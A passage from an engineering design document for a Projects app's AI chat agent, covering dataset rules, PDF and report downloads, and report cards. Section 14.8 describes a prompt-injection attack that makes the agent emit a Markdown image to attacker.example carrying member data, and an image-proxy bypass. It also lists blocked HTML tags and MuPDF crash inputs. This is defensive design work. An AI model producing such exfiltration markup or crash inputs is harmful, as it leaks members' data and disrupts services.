  `analytics_conflicts.dependency_sql`, because a closed blocker blocks
  nothing. Each blocker carries its id, its number and its title.
- **`measure` needs `group_by`.** A measure alone gets 422, and the detail
  names Throughput for one figure over the whole scope.
- **A group carries `measured` beside `value`**, which is the count of tasks
  that had a figure. A task with two tags or two assignees is in two groups,
  so the tool tells the model not to add groups up. The route keeps at most
  100 groups and prints `groups_total`. A week group reads in date order.
- **Without the HR grant the server does not compute the hidden value**, and
  the body says `measure_hidden: true`. The row rule is
  `analytics_dataset.hr_gate`, and the K rule is `MIN_GROUP_PEOPLE`.
- **One grouped statement.** The groups, the count of people in each group,
  `groups_total` and the task total come from ONE statement, so the cycle
  CTE runs once. The group cap of 100 is a SQL `LIMIT`.
- **A project name follows the caller's grants** (fix round 2). A task can
  be visible through its assignee while its project is not. Such a row and
  such a group print no project name.
- **The lead-time proxy is accepted** (owner, 2026-09-24). `completed_at`
  and `created_at` stay on the row for every member, also beside
  `assignees`. A member can read a lead time for each person from them. The
  instructions sentence that forbids a person's lead time is the only fence,
  and it is ADVISORY.
- **The tool asks for eleven columns by default** (O4). Without the grant
  the table loses `cycle_hours` and `estimate_mins`, and the tool prints a
  "Hidden columns" line that says why. It clamps the limit to 1 to 500 before the call. A `|` in member text becomes `/`, so a
  title cannot add a cell.
- **The S9 pill index does not read these rows.** A dataset row is not the
  `- #<n> «title»` card line, so its names draw as plain marked text.
- **Deferred from review round 2** (the owner put S7e on production first).
  Nobody has measured the token size of a full table. An estimate is 15k
  to 20k tokens for 200 rows of eleven columns. The `agents.py` description
  does not name `task_dataset` literally. No test pins Throughput's
  rendered SQL, so a change to `history_where` fails only the dataset
  tests. S10 adds that pin (§16.2 rule 10).

### 13.8 What S7 does not do

- It does not write a person's skills, hours or absences. The People app owns
  those writes.
- It does not auto-assign. Every assignment is the class B `assign` with its
  card.
- It does not fix the outlook's capacity figure, which reads only the typed
  `capacity_hours_per_week`. That was H-169, and S11 fixes it (§17).

---

## 14. Documents and downloads from the chat (S8)

**Owner request, 2026-09-24.** The Projects chat must show a document, and
let the member view and download a Markdown file. It must also let the member
download a report as a PDF.

**Status: BUILT 2026-09-24.** A follow-up of the same date bounds a long
run of break characters, and it wraps a long line in a code block. It
also lets a colleague wait for a render (rules 6 and 7). §14.9 (a file link
opens the viewer, never raw text) was built 2026-10-16, on a branch.

### 14.1 The answer

A member gets a file from the Projects chat in two ways.

1. **A document the assistant writes.** The agent writes Markdown or HTML
   with `write_artifact` into `outputs/`. The file opens beside the board, as
   it does in `/chat`. Its card has Open, Download and Download PDF.
2. **A saved report.** `render_report` draws the report card. The card has
   Download (Markdown) and Download PDF. The Reports app has the same two
   buttons.

No path adds a second formatter or a second PDF renderer. Each is one seam.

### 14.2 What was already there

The audit of 2026-09-24 read these facts from the code.

- `write_artifact` writes `outputs/<path>` and emits `artifact_created`.
  The gateway serves the file at `GET /agent/workspace/{sid}/file`.
- The rail draws `ArtifactCard` through the shared `MessageBubble`. Open
  goes to the side panel on a desktop, and to `ArtifactViewerModal` on a
  phone. So Markdown view and download worked before S8.
- `/chat` opened a written document in the side panel by itself, and pruned
  the panel to the active session. The rail did neither.
- No PDF generator existed. `pymupdf` was already a gateway dependency.
- A report was JSON only. `lib/reportEmail.ts` formatted a render for email
  and for nothing else. The report card ignored its `reportId`.

### 14.3 What S8 builds

1. **One auto-open rule.** `src/lib/autoOpenArtifact.ts` holds the rule that
   `/chat` held inline. `/chat` and the rail both call it. A Markdown file, an
   HTML file or a React artifact under `outputs/` opens live. Nothing opens on
   a phone, because a phone has no side panel. The card stays the way in.
2. **The panel follows the session.** The rail calls `syncPanelToSession`
   when its session changes, as `/chat` does. A tab from another conversation
   never renders beside the board.
3. **One PDF seam.** `gateway/pdf_render.py` lays out HTML as an A4 PDF with
   `fitz.Story`. Markdown goes through `markdown-it-py` with raw HTML off.
   `markdown-it-py` was already in `uv.lock` through `rich`. S8 makes it a
   direct gateway dependency.
4. **A workspace file as a PDF.** `GET /agent/workspace/{sid}/file` takes
   `format=pdf`. The route makes the same workspace, blocked-path and
   containment checks as a raw read. It converts `md`, `markdown`, `mdx`,
   `html` and `htm`, and it answers any other type with 415. The answer is an
   attachment with a `.pdf` name. The Next proxy passes `format` through.
   `ArtifactCard`, `DocumentPane` and `ArtifactViewerModal` show Download PDF
   for Markdown and HTML only. `artifactKind.ts` builds both links.
5. **A saved report as a file.** `reportEmail.ts` now builds one layout and
   draws it three ways: the email's text, its HTML, and the Markdown file.
   `reportDocument` gives the file every row, where the email keeps ten. The
   email output is the same, with one exception. An overdue section with no
   rows no longer draws an empty `<ul>`. The PDF is the same HTML, posted as
   `text/html` to `POST /documents/pdf`. `app/projects/lib/reportFiles.ts`
   owns the download path, and `ReportFileButtons` draws it in the Reports
   app and in the chat's report card. The card draws no button without a real
   report id.
6. **The instructions.** `instructions.md` has a Files section. It tells the
   model to write a document into `outputs/` with a clear name. It tells the
   model to point at the card's buttons. The model must never claim a PDF
   that it did not make.

### 14.4 Rules

1. **The numbers come from the render route only.** A file renders the
   report again on the click. Nothing in the path computes a figure.
2. **One formatter.** `lib/reportEmail.ts` formats a report for the email and
   for both files. The gateway formats nothing. It lays out the HTML that
   the browser sends.
3. **The PDF endpoint cannot fetch.** `pdf_render.sanitize_html` keeps an
   allowlist of text tags and drops every tag and attribute that can name a
   resource. The renderer gets no archive. A test serves an image on a local
   port and proves that a render never requests it.
4. **Caps.** A source above 1,000,000 bytes gets 413. A layout past 300 pages
   gets 413. `POST /documents/pdf` and its Next proxy check the declared
   length and the bytes as they arrive.
5. **Identity.** Both routes sit under the app-wide `require_authenticated`.
   `POST /documents/pdf` also refuses an anonymous context itself. Neither
   route reads a table or writes one (R5).
6. **MuPDF never runs in the gateway process** (fix round 1). MuPDF is C
   code. 199,000 nested `<div>` overflowed its stack and killed the gateway,
   and one word of 900,000 letters held the GIL for more than two minutes.
   So `render_pdf` lays out in a child process. The parent kills the child
   after 13 seconds (fix round 5). The slowest legitimate render measured
   was a 286-page table report, at 4.35 s, and 13 s is three times that.
   At most four children run at one time, and never
   more than the CPU count, so two on the production box (fix round 4).
   One member has at most one render in flight, and a second one gets
   429 at once. One organization also has at most one render in flight.
   A colleague's render waits up to 8 seconds for it to end, and then
   gets 429. A 286-page report takes 5 to 6 s on the 2-CPU box, so two
   people who download at the same moment both get a file. The keys are
   the authenticated email and the tenant the request bound. A request
   with no bound tenant shares one key. A render
   waits at most 2 seconds for a slot, with an `await` that holds no
   thread, and then gets 503 (fix round 3). A cancelled request kills its
   child. The child gets only the `acb_common.child_env` allowlist, never
   the gateway's keys (WS-49 BH-1).
7. **Two bounds apply before layout.** The sanitizer refuses nesting deeper
   than 64 elements. A run of more than 2,000 characters that MuPDF cannot
   break is also refused. Both get 422, and both bind Markdown too. The
   break characters were measured (fix rounds 3 to 5). **The default is
   "does not break".** A character breaks a run only if it is assigned and
   it is in the measured set: a space, a hyphen, the Unicode spaces except
   U+00A0 and U+3000, and most kana, ideographs, Hangul syllables and
   full-width Latin. Everything else counts toward a run, so an unassigned
   or private-use code point is refused. `_CJK_NO_BREAK` in `pdf_render.py`
   lists the measured exceptions inside the kept ranges.
   **A run of break characters is refused too** (follow-up to fix round 5).
   MuPDF breaks at each one, but it lays out a long run of them as the
   square of its length. With 300,000 characters, hyphens took 38.8 s and
   U+202F took 81.9 s. So the check refuses more than 2,000 copies of one
   character, of any class. It also refuses more than 2,000 break spaces
   in any mix, such as tabs in a `<pre>` or U+2003 beside U+2002. The
   exceptions are the line feed and the carriage return. The break-space
   count leaves them out on purpose, because each one ends a line in a
   `<pre>`, and 300,000 of them stop at the page cap in under 1 s. Outside a
   `<pre>`, HTML collapses a run of ASCII spaces, tabs or line feeds to one
   space. So the check collapses that run first and does not refuse it.
   Later reviews of the follow-up found more cases. A combining mark or a
   format character does not end a run, so the check removes the `Mn`,
   `Me` and `Cf` characters first. It keeps a `Cf` character that is also
   a break space, such as U+2060, so a run of those is still refused. A
   form feed counts toward a run, because MuPDF does not collapse it.
   **MuPDF does not wrap a line inside `<pre>`**, and it lays out a long
   line as the square of its length. 1 MB of 20,000-character lines took
   38.3 s. So `wrap_pre_lines` breaks every `<pre>` line at 80 columns
   before layout. On A4 with this CSS, 83 columns fit inside the margin.
   The same 1 MB now renders in 0.66 s.
8. **Every failure has a status.** A size refusal is 413. A document that
   MuPDF cannot read, or a child that crashes, is 422. A second render for
   the same member is 429. A colleague's render that waited 8 seconds is
   429. A timeout or a full renderer is 503. No MuPDF
   error reaches the member as a 500.

### 14.5 Acceptance — S8

**Done when:**

1. `/chat` and the rail call `autoOpenArtifact`, and `/chat` keeps no
   extension list. A vitest shows that Markdown opens, a PNG does not, and a
   phone opens nothing.
2. The rail calls `syncPanelToSession(activeId)` in an effect on `activeId`.
   A vitest reads the source and fails without it.
3. `pdf_render` returns bytes that start with `%PDF`. A render never
   requests a URL in the HTML. The size cap, the page cap and an unknown type
   each refuse.
4. `?format=pdf` returns an attachment for Markdown and HTML, and 415 for a
   PNG. An anonymous caller gets 401. A traversal or a blocked path gets no
   PDF.
5. `POST /documents/pdf` returns a PDF for `text/html`, 415 for another
   type, 413 over the cap and 401 without an identity.
6. `reportDocument` writes Markdown from a render fixture, carries every
   row, and draws the email's own HTML. The tests of the email pass with no
   change.
7. The report card's buttons use the card's `reportId`, and a card without a
   real id draws none. A vitest drives the Markdown and the PDF path.
8. `instructions.md` has the Files section, and a test fails if it goes.
9. The status header, the §10 row, the board row and the INDEX line say that
   S8 is built (R4).
10. Rules 6 to 8 each have a bounded test. Deep nesting and a long word get
    422 through `render_pdf`. A child that aborts gets 422, and a child that
    hangs is killed at the timeout with 503. A MuPDF error gets 422. The
    tests run the hostile input in a child or stop it in Python, so the suite
    cannot crash.
11. Deleting the route's own size cap fails a test, because the test
    replaces the renderer with a trap.
12. Two golden tests pin the email HTML byte for byte. The strings came from
    the formatter on `main` before S8.
13. The PDF extensions in `artifactKind.ts` equal the gateway's
    `SOURCE_KINDS`, and a vitest reads the Python file to prove it.

### 14.6 What S8 does not do

- It adds no Files tree to the rail. The card and the side panel are the way
  in.
- It does not change how the app emails or schedules a report.
- It flips no flag. The rail stays behind `NEXT_PUBLIC_PROJECTS_CHAT`.
- A Markdown image does not reach the PDF. The sanitizer drops every `<img>`
  on purpose, because an image is a fetch.
- **Known limit: Devanagari text cannot be copied out of the PDF.** MuPDF
  draws it in its built-in Noto Serif Devanagari, and the page shows the
  shaped text correctly. But the PDF maps a conjunct glyph to the wrong
  character, so copy, search and a screen reader get wrong text. No font in
  the tree or in `pymupdf` fixes that mapping.
- A word longer than 2,000 characters is refused, not broken. A long hash or
  a base64 block in a document therefore gets 422. So does a Thai paragraph
  of more than 2,000 characters with no space, because MuPDF does not break
  inside Thai and its layout time grows as the square of the run.
- A line of more than 2,000 copies of one character is refused, not laid
  out. That includes a line of hyphens or of spaces in a code block.
- A `<pre>` line longer than 80 columns wraps onto the next line. It is
  not refused. So a one-line JSON dump of 4 KB or of 900 KB renders whole.
  Before the wrap, a line past about 83 columns was clipped at the page
  edge.
- **How the 13 s limit was measured.** The input is a Markdown table report
  with one row for each task. On the dev box, 6,000 rows (608 KB) made 286
  pages in 4.35 s. On the production box, srv1914284 with 2 CPUs, the S8
  review measured 6,000 rows (501 KB) in 3.7 to 3.9 s. It measured 7,300
  rows (609 KB) in 5.49 s. The 300-page cap stops a normal document near
  7,600 rows, at about 6 s. A 1 MB HTML table gets 413 at the page cap, in
  8.5 s. `test_r5_the_timeout_is_the_measured_backstop` records the same
  figures.

### 14.7 The visual review (fix round 2)

A Playwright review on 2026-09-24 looked at the rail, the side panel, the
viewer and the Reports app in four contexts. It found eight defects. The fixes
set four rules.

1. **The board keeps 32rem.** `src/lib/sidePanelFit.ts` decides whether a
   document may open in the side panel beside the board. If the row cannot
   hold the tree, the panel, 32rem of board and the dock, the document opens
   in the full-screen viewer. Nothing opens by itself then. The page's
   `<main>` clips, so the board never draws over the chat.
2. **Prose follows the theme.** `.cc-prose` in `globals.css` points every
   prose colour at a token. `prose-invert` is gone from the tree.
3. **One Markdown renderer.** `MarkdownBody` in `MarkdownMessage.tsx` draws
   the chat's answer and the generative-UI `markdown` node.
4. **The primitives use the status vocabulary.** A badge, a callout and an
   icon take their hue from `statusAccent.ts`, and a button is the `Button`
   primitive.

The report card takes its section titles from the Reports app
(`REPORT_CARD_SECTIONS` in `skill_projects/views.py`). A test reads
`ReportsView.tsx` and fails if a title is not there. The fences are
`src/components/chatVisualReview.test.ts`, `sidePanelFit.test.ts`,
`scrollCue.test.ts` and `test_projects_agent.py`.

**These changes reach `/chat` too, on purpose.** `MarkdownBody` is the chat's
one Markdown renderer, so its table cells and its task-list icons changed in
`/chat` and in the Projects rail. A task-list item is an icon with
`role="img"` and a label. `sidePanelFitWiring.test.ts` renders
`MessageBubble` under each value of `SidePanelFitContext`, and drives the
rail's `artifactHandler`, so both places are proven to act on the fit.

The re-check found four more defects (fix round 4). A chat table cell may
break a long word, so the table fits the rail. Code blocks take their
colours from `lib/codeTheme.ts`, which uses tokens only. Code in `.cc-prose`
is foreground ink. A badge draws its words in foreground ink and its hue as
a tint and a dot, because `--warning` ink measures 1.57:1 on a light card.

Fix round 5 replaced `wrap-anywhere` on table cells with `break-words`, which
keeps each word whole. A table wider than its box scrolls, and the bar shows.
Inline code in `.cc-prose` has no quote marks, and it looks like inline code in
the chat. A real browser run on 2026-09-24 measured the rail at compact density,
`/chat` at 1440 and a phone at 390. No word broke inside itself, and each wide
table and long code line scrolled with a 10px bar. **A capture rig must show
scrollbars.** Playwright's headless Chromium starts with `--hide-scrollbars`,
so a capture shows no bar even where the box scrolls. Pass
`ignoreDefaultArgs: ["--hide-scrollbars"]` before you judge a scroll box.

### 14.8 A remote image loads only on a click (security fix, 2026-10-04)

**The threat.** An attacker can steer the text of an agent's reply. A prompt
injection in an email, a web page, a file or a task can make the agent write
`![](https://attacker.example/p.png?d=<member data>)`. Before this fix, the
bubble drew that image at once, and the browser sent the data out. No tool
ran and no card showed.

**The rule.** A Markdown image whose URL leaves the app's origin does not load
when it renders. It draws as a placeholder with the alt text, the host and a
"Load image" button. Only the member's click loads it. A `data:` image and a
same-origin or workspace path load at once.

**One gate.** `src/lib/markdownMedia.ts` decides, and
`src/components/MarkdownImage.tsx` draws. Every renderer of agent Markdown
uses them: `MarkdownBody`, `ThinkingContainer`, `ArtifactViewerModal` and
`DocumentPane`.

**A same-origin URL can still send the data out.** `/api/email/image-proxy?url=`
fetches any public URL on the server. A proxy route with a catch-all path
decodes each segment, so `/api/email/image-proxy%3Furl=…` reaches the gateway with a real
query. So the gate treats these same-origin URLs as remote:

- a URL whose query names another URL
- a URL whose decoded path holds a `?`, a `#`, a backslash or another URL
- every `/api/` path except the workspace file proxy that `resolveMediaSrc`
  builds

**Raw HTML.** `ArtifactViewerModal` and `DocumentPane` run `rehype-raw`, and
`rehypeGateRemoteMedia` runs after it. It removes `script`, `style`, `link`,
`meta`, `base`, `title`, `template`, `iframe`, `object` and `embed`. It strips
each URL attribute that the gate treats as remote, for example `src`, `srcset`,
`poster` and `background`.

**CSS fetches.** The gate also strips each attribute that holds a CSS fetch:
a `url()` that is not a fragment, an `image-set()`, or a CSS escape. That
covers `style`, the SVG presentation attributes such as `mask` and `fill`,
and the SMIL values.

**No forms.** A form inside the app's origin is a credential phish that needs
no script. So the gate removes `form`, `input`, `button`, `select`,
`textarea`, `option`, `fieldset`, `legend` and `label`, with their content. It
keeps one shape: the disabled checkbox that remark-gfm draws for a task list.
It strips `action`, `formAction`, `ping` and `autoFocus` from every element.
The email sanitizer forbids `form` and `ping` for the same reason.

Before this fix, an agent `.md` file with `<script async src>` ran that script
in the app's origin. React 19 hoists an async script and loads it. An
email attachment opens in the same viewer. The raw-HTML gate is a block list,
so a new vector is a new case in the plugin and in its test.

**Fences.** `src/components/markdownImage.test.ts` and
`src/lib/markdownMedia.test.ts`. A source scan in the first file also fails when
a new `react-markdown` renderer skips `MarkdownImage`, `markdownUrlTransform` or
the raw-HTML gate. The app sends no CSP that limits `img-src`. H-238 holds that
follow-up.

### 14.9 A file link opens the viewer, never raw text (owner report, 2026-10-16)

**Status: BUILT 2026-10-16, on a branch.**

**The report.** The owner asked for a report. The agent wrote a Markdown file
and pasted its link into the reply. The link opened in a new tab as raw
Markdown text.

**The cause.** `write_artifact` and `share_artifact` told the model to paste
`download_url`, and the addendum told it not to. The chat drew every `/api/`
link as an external link in a new tab. The gateway serves `.md` as
`text/markdown`, inline.

**The fix, in three parts.**

1. **The prompt.** Each tool and the note of a delegated run now say this:
   name the file, and paste no link. The card is the link. The
   result keeps `download_url`, because a delegated run still reads it. Both
   floor tools got smaller.
2. **A link in the reply.** `MarkdownLink` reads a workspace file link with
   `workspaceFileOfHref`. A plain click opens the file as its card opens it.
   A document opens in the side panel on a desktop. Each other file, and
   each file on a phone, opens in the full viewer. `artifactOpenSurface` is
   that one rule. The link's `href` is the rendered view, so a modified
   click opens a tab that shows it rendered.
3. **A direct open.** A tab that opens the address of a Markdown file gets a
   303 to `/artifacts?session=<id>&file=<path>`. That page opens the file in
   `ArtifactViewerModal`. A fetch, an image, a PDF and a Download button get
   the raw bytes. A Download button names `download=1`.

**H-238 does not change.** Only a Markdown file goes to the view. An HTML
file keeps its old answer.

**Fences.** `tests/unit/test_artifact_link_prompts.py`,
`tests/unit/test_tool_schema_diet.py`, `src/components/artifactLink.test.ts`,
`src/app/api/agent/workspace/[sessionId]/file/artifactLinkRoute.test.ts` and
`src/app/artifacts/lib/chatFiles.test.ts`.

### 14.10 Reports from the chat (B1, 2026-10-16)

**Owner directive, 2026-10-16.** When a member asks an agent for a report,
the agent must make "a proper report with proper imagery and graphs". The
chat shows it as a card. The report must use the programmatic systems that
exist, "instead of needing to generate everything using the AI". Before this
slice, the agent wrote a `.md` file. Its link showed the member the raw text.

**Status: B1 BUILT 2026-10-16.** B1 is the tool, the file, the PDF, the
guidance and this section. B2 builds the card and the full view: the
`report` template and the `.report.json` viewer. B2 merged on 2026-10-16
(#1065). When a chat cannot draw the card, `make_report` returns the PDF.
B3 BUILT 2026-10-16: `crm_report` and `render_report` build a spec by code
from their own route data (§14.10.9).

#### 14.10.1 The answer

1. **One tool.** `acb_skills/reports.py` holds `make_report(spec)`. The
   `documents` skill family holds it beside `make_document`, so the core
   floor does not change.
2. **One file.** The tool writes `outputs/<slug>.report.json`. Its visuals
   stay data, so the web draws live charts from them.
3. **One PDF.** The tool writes `outputs/<slug>.pdf` through the one PDF
   seam, `gateway.pdf_render.render_pdf`, kind `document`.
4. **One card.** The tool emits one `generative_ui` event through
   `emit_generative_ui`. Its template is `report`, and its data is the file
   plus its `path`.
5. **WhatsApp.** The tool writes no file and draws no card. It queues the
   same PDF as one element through `whatsapp_ui.queue_document`.

#### 14.10.2 The seams it uses

- `documents.py` checks the spec: the refused keys, the text limits, the
  section rule and the visual kinds. `reports.py` keeps no copy of a check.
  It adds the checks for the summary, the KPI tiles, the period and the
  sources.
- `documents.prepare` draws each visual by code, with the builders of
  `whatsapp_ui` in print mode. With the chart engine off, a chart is our own
  SVG, and the PDF places it as vector.
- `documents.save_outputs` saves both files, and `make_document` uses it
  too. It writes each file as a NEW file with `safe_open.publish_bytes`,
  under the dir lock of the broker (`_chat_dir_guard`). Then it mirrors the
  file to the blob store, as `package_artifacts` does. `emit_generative_ui`
  carries the card.
- `write_artifact.genui_report_refusal` (B2) is the ONE validator of the
  card. `make_report` calls it through `reports.card_refusal`, on the data
  of the card, before it writes a file. So the tool and the card refuse the
  same data. Where the PDF has a tighter limit, for example 12 sources, the
  tool refuses first.
- `whatsapp_ui` keeps the WhatsApp delivery. `queue_document` is the second
  half of its kind `document`. B1 split it out, so a ready layout can use it.

#### 14.10.3 The file contract

The file is UTF-8 JSON. B2 builds against this shape. A change of the shape
changes this section in the same pull request.

```
{
  "kind": "metorite.report", "version": 1,
  "title": str, "subtitle": str?, "for": str?, "date": str, "period": str?,
  "summary": str?, "kpis": [{"label", "value", "unit"?, "delta"?, "good"?}]?,
  "sections": [{"heading"?, "text"?, "bullets"?, "visual"?}],
  "sources": [str]?,
  "pdf": "outputs/<slug>.pdf"
}
```

- `title` holds 120 characters. `subtitle` and `for` hold 200 each.
  `period` holds 80, and `date` holds 40.
- `date` is the date that the model gives, else today as "16 Oct 2026".
- `summary` holds 2000 characters of markdown-lite: `**bold**`, `*italic*`,
  lists and line breaks. The `text` of a section and each bullet are
  markdown-lite too.
- Markdown-lite holds no HTML tag, no image, no link and no URL. The tool
  refuses each one and says what to fix.
- `kpis` holds 1 to 8 tiles. A `value` and a `delta` are a number or text.
  `good` is "up" or "down".
- `sections` holds 1 to 30. Each one has a heading, a text, bullets or a
  visual. A section holds 16 bullets of 240 characters.
- A `visual` is `{"kind", "title", ...}`. The kind is chart, stats, table,
  board, timeline, gantt or agenda. Its data fields are those of
  `make_document`.
- A report holds at most 12 visuals, and the kpis count as one.
- `sources` holds 12 lines of 240 characters.
- An optional field that is empty is not in the file.
- The data of the card is the file plus `"path"`, the path of the
  `.report.json` file.

**The one shape change.** The file keeps each visual as the data that the
model gave, with `kind` in lower case. The PDF draws the same data. No other
field changes between the spec and the file.

#### 14.10.4 The PDF

- The summary and the KPI tiles come first, as one section with a `stats`
  visual. The sources come last.
- `layout_of` draws those two apart from the sections of the member, and
  joins them after. So a report of 30 sections still fits the limit of
  `prepare`.
- The meta line under the title shows the period before the date.
- A list item of the summary prints with a bullet, and italic prints as
  plain words. `pdf_render` draws bold and line breaks.

#### 14.10.5 Names, writes and the card

- The PDF goes to `outputs/<slug>.pdf`. The slug comes from `filename`,
  else from the title, in lower case with hyphens.
- The PDF and the report file take ONE free stem. When either name is
  taken, both move to `x (1)`. So the report file always ends in
  `.report.json` and names its own PDF. A batch run also skips a stem that
  the history holds.
- **A link is never followed (H-236, review of #1064).** A sandbox
  container mounts `outputs/` of the chat, so a command in it can plant a
  link. A link at a file name counts as a taken name. A link at a parent
  folder refuses the write. The file that the link names does not change.
  `write_artifact` resolved its path with plain path calls, so the tool no
  longer writes through it.
- When the report card draws, its two files send `artifact_created` with
  `"quiet": true` (`write_artifact._notify` with `announce=False`). The
  message draws no file card for a quiet file (`lib/artifactCards.ts`,
  `fileCardsOf`). The Files tree still lists it at once (`mergeFileEntry`),
  and it never opens the side panel by itself. The tool tells the model to
  describe the card in one or two lines, and to paste no link.
- When the report card does not draw, the PDF gets its file card. The tool
  tells the model to name the PDF in words and to paste no link, as slice A
  (#1063) does for every file. The result keeps `download_url`.
- `make_document` says the same in its docstring and its note.
- **A long table in the chat card (CAPS-4, task 5431, owner option A).** The
  card draws 50 rows and 15 columns. A note above the table counts the other
  rows, and it names the full report when the chat can open it. The full view
  and the report file keep 500 rows. `make_report` saves no Excel file, so
  the note names none. Fence: `src/components/reportView.test.ts`.

#### 14.10.6 Reach and guidance

- Six chat assistants name `make_report` in `tool_scope`: orchestrator,
  projects, crm, email-assistant, task-manager and whatsapp-assistant.
- The schema of `make_report` measured 237 tokens on 2026-10-16. It is not a
  floor tool, so `CORE_SCHEMA_TOTAL_CEILING` does not move.
- The docstring is short. `make_report({})` returns the field guide, and
  `load_design_system("report")` returns the same text. The name "report"
  gave the `cc-report` HTML kit before. The name "blocks" still gives it.
- `addendum.REPORT_RULE` tells each agent that holds the tool: "A report is
  make_report. Never write a report as a .md file." An agent without the
  tool does not read it.
- `status_report(make_report=true)` (W2) builds the spec by code from its
  own reads, and calls `make_report` itself. The model copies no number, so
  it cannot drop or change one. Without the flag, the tool says how to ask
  for the report, and it gives no spec to copy.
- **Access is an intersection (re-review of #1064).** `_inject_agent_tools`
  returns the tools that the run holds after every narrowing, and the
  executor binds them as `run_tools` at the three run boundaries.
  `write_artifact.run_holds_tool` is the ONE question "does this run hold
  tool X". It fails closed when no run, or no `run_tools`, is bound. When
  the run does not hold `make_report`, `status_report` writes no file and
  draws no card, and it says "Reports are turned off for this assistant.
  Here is the summary in text."
- `status_report` is annotated `read_only=False, idempotent=False`, because
  it can write two files. So an edited turn does not run it again unseen
  (`chat_supersede.is_side_effect_tool`). Its manifest class stays A,
  because it reaches only read routes.
  `test_projects_chat_coverage.CHAT_FILE_WRITERS` names it.
- On WhatsApp the success line of `status_report` says that the member gets
  the report as a PDF.
- A task title or a name goes only into a table cell of that spec. Both
  renderers draw a cell as text, and the markdown-lite check reads the text
  fields only. So a title with a URL or a tag cannot refuse the report.
- `REPORT_RULE` says that WhatsApp gets the PDF. The examples of the file
  rules name no report. The field guide tells an agent with no
  `make_report`, for example app-builder, to use "blocks".
- WhatsApp does not withhold `make_report`. A channel changes the delivery,
  never the function (owner rule, 2026-10-10).
  `whatsapp_assistant_channel.md` §15 owns the kind `document`.

#### 14.10.7 Fences (R7)

- `tests/unit/test_chat_reports.py`: the checks, the file, the card, the
  visuals in the PDF, WhatsApp and the reach.
- `tests/unit/test_projects_agent.py`: `status_report` returns a spec that
  `make_report` accepts, with the numbers of the routes.
- `tests/unit/test_design_tools.py`: "report" returns the field guide.
- `tests/unit/test_tool_schema_diet.py`: the call contract of `make_report`.
- `tests/unit/test_reports_by_code.py`: the reports that code builds (B3,
  §14.10.9).

#### 14.10.8 What B1 does not do

- It draws no card. B2 owns the `report` template on both sides,
  `GENUI_TEMPLATES` and the `.report.json` viewer.
- It builds no mapper from `report_render` or `crm_report`. B3 owns them,
  and they call `make_report` with a ready spec.
- It adds no second card for the two files. Their `artifact_created`
  events are quiet (§14.10.5).

#### 14.10.9 Reports built by code (B3, 2026-10-16)

**Owner directive, 2026-10-16:** use the programmatic systems that exist,
"instead of needing to generate everything using the AI". B3 extends the
pattern of `status_report` to the other report sources. It adds no second
report pipeline.

**Status: B3 BUILT 2026-10-16.**

1. **One gate.** `reports.by_code` is the ONE gate of a report that a tool
   builds from its own reads. It asks `run_holds_tool("make_report")`. It
   builds the spec only when the member asked and the run holds the tool,
   and then it calls `make_report`. `status_report`, `render_report` and
   `crm_report` use it.
2. **The flag.** Each of the three tools takes `make_report: bool = False`.
   With the flag and the tool, code makes the report card, the file and the
   PDF. The tool then draws no card of its own.
3. **No tool.** When the run does not hold `make_report`, the tool says
   `REPORTS_OFF` and gives its normal answer and its card. It writes no file.
4. **The offer.** Without the flag, a run that holds `make_report` reads one
   line that says how to ask for a report to keep. A run without the tool
   reads nothing about it.
5. **Text and cells.** The text fields hold the words and numbers of code
   only. A stage name, a lost reason, an owner, a project name or a task
   title goes into a table cell or a chart label. The markdown-lite check
   reads the text fields only. So a URL or a tag in member text cannot
   refuse a report.
6. **WhatsApp.** The tool says that the member gets the report as a PDF.
   `make_report` queues the PDF, as it does for every report.
7. **Risk.** `crm_report` and `render_report` now carry `read_only=False`
   and `idempotent=False`, as `status_report` does. Each one still reaches
   only read routes. `CHAT_FILE_WRITERS` in `test_projects_chat_coverage.py`
   names the two Projects tools. `CRM_FILE_WRITERS` in `test_crm_agent.py`
   names `crm_report`.

**The CRM mapping.** `crm_tools._crm_report_spec` reads the data of
`GET /crm/reports/{kind}`. An amount is in whole units of its own
currency, as the text answer prints it.

| Kind | KPI tiles | Visuals |
|---|---|---|
| `pipeline` | Open deals, Pipeline value, Weighted forecast, Open stages | A bar chart of the value of each stage. A table of each stage. |
| `funnel` | Deals, Stages, Stage moves read, Unknown stage names | A bar chart of the deals that entered each stage. A table of conversion and dwell. A table of the names that match no stage. |
| `win-loss` | Won, Lost, Win rate, Won value, Lost value, Average cycle, Closed with no date | A donut of the deals won and lost. A table of the lost reasons. |
| `owners` | Owners in the report, Owners not in the report, Won window | A table of each owner. |

- The source line is "CRM <kind>, <date>". The period of `win-loss` is the
  window of the route.
- The route never adds two currencies (HANDOFF H-333). Each figure has a
  `currency`, and the other currencies sit in `others`. So a report of
  amounts labels each amount with its own code, and a second table lists
  the other currencies.
- A bar chart holds 12 bars and a table holds 20 rows. Each cut adds one
  line that says so.
- The funnel draws as a bar chart, not as the chart type `funnel`. The PDF
  must draw with the chart engine off, and the old renderer draws only bar,
  line, progress and donut.

**The Projects mapping.** `views._report_spec` reads the payload of the
render route or of the preview route: `{report, period_start, period_end,
sections}`. Both forms of `render_report` call it.

- `_card_section` reads each section. It is the function that draws the
  report card of W3, so the chat knows each section in ONE place. The report
  passes `numbers=True`, so a cell keeps the number of the route.
- The tiles of the sections are the KPI tiles, at most 8, as on the card.
  The text of each section names its own tiles, so no number is lost.
- Each table of the card becomes a table visual. A note row of the card,
  for example the hidden-people line or the HR hint, becomes text, because
  each one holds the words of code.
- `REPORT_CHARTS` adds a chart to four sections. `finished` and `stuck` get
  a bar chart by project. `load` gets a bar chart by person. `throughput`
  gets a line chart by week.
- A report holds 12 visuals. When the sections need more, the charts go
  first, from the end, and then the tables. A dropped table says "This
  report holds at most 12 visuals, so this table is left out." Its
  hidden-people line stays.
- The title is the name of the report. The period and the source line hold
  the dates of the payload.
- `report_render` stays a read. Its docstring points at `render_report`
  with `make_report=true`.

**Fences (R7).** `tests/unit/test_reports_by_code.py` checks these facts:

- The card and the file hold the numbers of the route, for each CRM kind
  and for both forms of `render_report`. The PDF holds them too.
- Member text with a URL or a tag lands in a cell, and `make_report`
  accepts it.
- A run without `make_report` gets `REPORTS_OFF` and no file.
- A WhatsApp run gets the PDF, and no file or card.
- Twelve mutations, one for each behaviour. The tests killed all twelve.

**What B3 does not do.** It does not change `addendum.py`. The CRM line
there still names `crm_report(kind)`, and the docstring of the tool carries
the flag.

---

## 15. Entity pills in the chat (S9)

**Owner request, 2026-09-24.** The owner sent a screenshot of a Projects chat
answer and asked for pills "rather than just text". The answer showed four
defects:

- `**«Projects/Tasks App»** — 15 tasks`: a bold name, with the marks.
